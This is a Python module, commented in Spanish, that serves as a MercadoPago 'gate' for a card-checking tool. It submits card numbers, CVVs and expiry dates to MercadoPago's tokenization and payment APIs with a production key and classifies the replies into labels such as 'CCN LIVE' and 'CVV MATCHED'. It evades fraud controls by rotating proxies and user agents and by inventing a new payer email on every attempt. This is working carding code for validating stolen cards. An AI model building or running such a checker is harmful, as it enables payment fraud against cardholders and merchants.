"""Gate de MercadoPago, en dos niveles de costo.

Replica el flujo de Checkout Transparente con un access token de producción:

    1. POST /v1/card_tokens    -> id de token de un solo uso
    2. POST /v1/payments       -> veredicto (approved / rejected / in_process)

`level="tokenize"` se queda en el paso 1: no cobra, así que no genera comisión,
pero tampoco hay veredicto del emisor. Solo detecta número inválido (Luhn),
fecha inválida y CVV mal formado, y las señales que trae el propio token.

`level="charge"` añade el paso 2 con el monto más bajo que acepta la cuenta
(medido: 5; por debajo devuelve 400 `invalid_transaction_amount`, cause 4037) y
con `capture=false`, de modo que si el pago queda autorizado no se captura.

La cuenta puede perder la captura diferida: entonces el 400 viene con cause 2077
(*Deferred capture not supported*). Como el token ya viajó en la petición
rechazada, el reintento emite uno nuevo y cobra con `capture=true`; ahí sí hay
comisión y el monto queda autorizado y capturado.

La comisión se cobra sobre el monto y es casi plana (5 -> 4.84, 15 -> 5.25), así
que subir el monto solo sirve para aflojar el antifraude, no para ahorrar.

El vocabulario de rechazo es el oficial de MercadoPago y no se solapa con el de
Stripe: el mapeo vive aquí y no en la tabla compartida `RULES`.
"""

from __future__ import annotations

import asyncio
import json
import uuid
from typing import TYPE_CHECKING

import httpx

from ..useragents import random_ua

if TYPE_CHECKING:
    from ..cardcheck import CardData

API = "https://api.mercadopago.com"
CARD_TOKENS = f"{API}/v1/card_tokens"
PAYMENTS = f"{API}/v1/payments"

# MercadoPago devuelve 400 `invalid_transaction_amount` (cause 4037) por debajo
# de 5, antes de evaluar la tarjeta.
MIN_AMOUNT = 5.0

# La cuenta puede quedarse sin captura diferida: 400 con cause 2077. En ese caso
# se reintenta con `capture=true` sobre un token nuevo, porque el primero ya
# viajó en la petición rechazada.
DEFERRED_OFF = "Deferred capture not supported"

RETRY_STATUSES = frozenset({500, 502, 503, 504})
MAX_ATTEMPTS = 3

# Errores de tokenización, que ocurren antes de crear el pago.
TOKEN_RULES: tuple[tuple[str, str, str], ...] = (
    ("invalid card_number_validation", "danger", "INCORRECT NUMBER"),
    ("card_number_validation", "danger", "INCORRECT NUMBER"),
    ("invalid_card_number", "danger", "INCORRECT NUMBER"),
    ("E301", "danger", "INCORRECT NUMBER"),
    ("E302", "danger", "INCORRECT NUMBER"),
    ("3034", "danger", "INCORRECT NUMBER"),
    ("invalid_expiration", "danger", "BAD EXPIRY"),
    ("E303", "danger", "BAD EXPIRY"),
    ("invalid_security_code", "danger", "BAD CVV FORMAT"),
    ("E304", "danger", "BAD CVV FORMAT"),
    ("E325", "danger", "BAD CVV FORMAT"),
    ("E324", "info", "CCN LIVE"),
)

# status_detail oficial -> veredicto. `cc_rejected_bad_filled_security_code` es
# la señal útil: el emisor aceptó el PAN y rechazó el CVV, es decir CCN viva.
DETAIL_RULES: dict[str, tuple[str, str]] = {
    "cc_rejected_bad_filled_security_code": ("info", "CCN LIVE"),
    "cc_rejected_bad_filled_date": ("danger", "BAD EXPIRY"),
    "cc_rejected_bad_filled_card_number": ("danger", "INCORRECT NUMBER"),
    "cc_rejected_bad_filled_other": ("danger", "BAD BILLING DATA"),
    "cc_rejected_insufficient_amount": ("info", "INSUFFICIENT FUNDS"),
    "cc_rejected_call_for_authorize": ("info", "CALL TO AUTHORIZE"),
    "cc_rejected_card_disabled": ("info", "CARD DISABLED"),
    "cc_rejected_duplicated_payment": ("info", "DUPLICATED PAYMENT"),
    "cc_rejected_invalid_installments": ("danger", "INVALID INSTALLMENTS"),
    "cc_rejected_max_attempts": ("info", "MAX ATTEMPTS"),
    "cc_rejected_blacklist": ("info", "BLACKLIST"),
    "cc_rejected_high_risk": ("info", "HIGH RISK"),
    "cc_rejected_card_type_not_allowed": ("danger", "CARD TYPE NOT ALLOWED"),
    "cc_rejected_other_reason": ("danger", "OTHER REASON"),
}


def verdict_token(raw: str) -> tuple[str, str]:
    """Veredicto con solo la tokenización: sin emisor, sin comisión.

    Un 201 no prueba nada por sí mismo; lo que informa son los errores de
    validación y las banderas del propio token.
    """
    text = raw or ""
    matched = _match(text, TOKEN_RULES, ("", ""))
    if matched[1]:
        return matched
    try:
        payload = json.loads(text)
    except ValueError:
        return "unknown", "UNKNOWN ERROR"
    if not isinstance(payload, dict):
        return "unknown", "UNKNOWN ERROR"
    if payload.get("luhn_validation") is False:
        return "danger", "LUHN FAILED"
    if payload.get("require_esc") is True:
        return "info", "REQUIRES CVV"
    return "info", "TOKENIZADA"


def _headers(token: str) -> dict[str, str]:
    return {
        "accept": "application/json",
        "content-type": "application/json",
        "authorization": f"Bearer {token}",
        "user-agent": random_ua(),
    }


def _payer_email(card: CardData) -> str:
    """Correo distinto por intento: repetirlo dispara `cc_rejected_high_risk`."""
    return f"probe.{card.number[-4:]}.{uuid.uuid4().hex[:8]}@example.com"


def _amount(target) -> float:
    raw = target.extra.get("amount") if target.extra else None
    try:
        value = float(raw) if raw is not None else MIN_AMOUNT
    except (TypeError, ValueError):
        return MIN_AMOUNT
    return value if value >= MIN_AMOUNT else MIN_AMOUNT


async def _tokenize(
    client: httpx.AsyncClient, card: CardData, ident: dict[str, str], token: str
) -> tuple[str, str, int]:
    """(token_id, raw, status). token_id vacío si falló la tokenización."""
    name = f'{ident.get("firstname", "")} {ident.get("lastname", "")}'.strip()
    body = {
        "card_number": card.number,
        "security_code": card.cvc,
        "expiration_month": int(card.month),
        "expiration_year": int(card.year),
        "cardholder": {"name": name or "TITULAR PRUEBA"},
    }
    response = await client.post(CARD_TOKENS, headers=_headers(token), json=body)
    raw = response.text
    if response.status_code in (200, 201):
        try:
            return str(response.json()["id"]), raw, response.status_code
        except (ValueError, KeyError, TypeError):
            return "", raw, response.status_code
    return "", raw, response.status_code


async def _pay(
    client: httpx.AsyncClient,
    card: CardData,
    target,
    key: str,
    token_id: str,
    capture: bool,
) -> tuple[str, int]:
    # `payment_method_id` se omite a propósito: MercadoPago lo deduce del BIN y
    # acierta la marca. Consultarlo antes es peor, porque /v1/payment_methods
    # devuelve todas las marcas del BIN y la primera `credit_card` no siempre es
    # la de la tarjeta.
    body = {
        "transaction_amount": _amount(target),
        "token": token_id,
        "description": f"probe {card.bin}",
        "installments": 1,
        "capture": capture,
        "payer": {"email": _payer_email(card)},
    }
    response = await client.post(
        PAYMENTS,
        headers={**_headers(key), "x-idempotency-key": uuid.uuid4().hex},
        json=body,
    )
    return response.text, response.status_code


async def attempt(
    card: CardData,
    ident: dict[str, str],
    target,
    key: str,
    proxy,
    timeout: float,
    level: str = "charge",
) -> tuple[str, int]:
    """Ejecuta el flujo. Devuelve (raw, status) del paso que decidió.

    `level="tokenize"` corta tras la tokenización: cero comisión.
    """
    proxy_url = proxy.random() if proxy else None
    async with httpx.AsyncClient(
        timeout=timeout, proxy=proxy_url, follow_redirects=False
    ) as client:
        token_id, raw, status = await _tokenize(client, card, ident, key)
        if not token_id or level == "tokenize":
            return raw, status

        # `payment_method_id` se omite a propósito: MercadoPago lo deduce del
        # BIN y acierta la marca. Consultarlo antes es peor, porque
        # /v1/payment_methods devuelve todas las marcas del BIN y la primera
        # `credit_card` no siempre es la de la tarjeta.
        raw, status = await _pay(client, card, target, key, token_id, False)
        if status == 400 and DEFERRED_OFF in raw:
            # Sin captura diferida: token nuevo y pago capturando.
            token_id, raw_token, status_token = await _tokenize(
                client, card, ident, key
            )
            if not token_id:
                return raw_token, status_token
            raw, status = await _pay(client, card, target, key, token_id, True)
        return raw, status


def _match(text: str, table, fallback: tuple[str, str]) -> tuple[str, str]:
    lowered = text.lower()
    for needle, kind, label in table:
        if needle.lower() in lowered:
            return kind, label
    return fallback


def verdict(raw: str, target=None) -> tuple[str, str]:
    """Traduce la respuesta de MercadoPago a (kind, label)."""
    text = raw or ""

    # Tokenización rechazada: la tarjeta ni llegó a evaluarse.
    if "card_number_validation" in text or '"id":"' not in text:
        matched = _match(text, TOKEN_RULES, ("", ""))
        if matched[1]:
            return matched

    try:
        import json

        payload = json.loads(text)
    except ValueError:
        return "unknown", "UNKNOWN ERROR"
    if not isinstance(payload, dict):
        return "unknown", "UNKNOWN ERROR"

    status = payload.get("status")
    if status == "approved":
        return "success", "CVV MATCHED"
    if status in {"in_process", "pending", "authorized"}:
        return "info", "PAYMENT IN PROCESS"
    detail = str(payload.get("status_detail") or "")
    if detail in DETAIL_RULES:
        kind, label = DETAIL_RULES[detail]
        # `bad_filled_date` es el rótulo de MercadoPago para cualquier rechazo
        # con ISO 54, y el emisor usa 54 tanto para fecha inválida como para
        # tarjeta vencida. Se informa el código en vez de afirmar la causa.
        iso = str((payload.get("additional_info") or {}).get("iso_response_code") or "")
        if detail == "cc_rejected_bad_filled_date" and iso == "54":
            return kind, "EXPIRED CARD (ISO 54)"
        return kind, label
    if DEFERRED_OFF in text:
        return "danger", "NO DEFERRED CAPTURE"
    if status == "rejected":
        return "danger", "REJECTED"
    message = str(payload.get("message") or "")
    if message:
        matched = _match(message, TOKEN_RULES, ("", ""))
        if matched[1]:
            return matched
    return "unknown", "UNKNOWN ERROR"


def is_dead(raw: str, status: int) -> bool:
    """Token inválido o revocado, o cuenta sin permiso de cobro."""
    if status == 401:
        return True
    lowered = (raw or "").lower()
    return any(
        marker in lowered
        for marker in ("access denied", "invalid access token", "unauthorized use")
    )


def is_rate_limited(raw: str, status: int) -> bool:
    return status == 429


def should_retry(status: int) -> bool:
    return status in RETRY_STATUSES


async def backoff(attempt_number: int) -> None:
    await asyncio.sleep(2**attempt_number)


__all__ = [
    "DEFERRED_OFF",
    "MIN_AMOUNT",
    "MAX_ATTEMPTS",
    "attempt",
    "backoff",
    "is_dead",
    "is_rate_limited",
    "should_retry",
    "verdict",
]
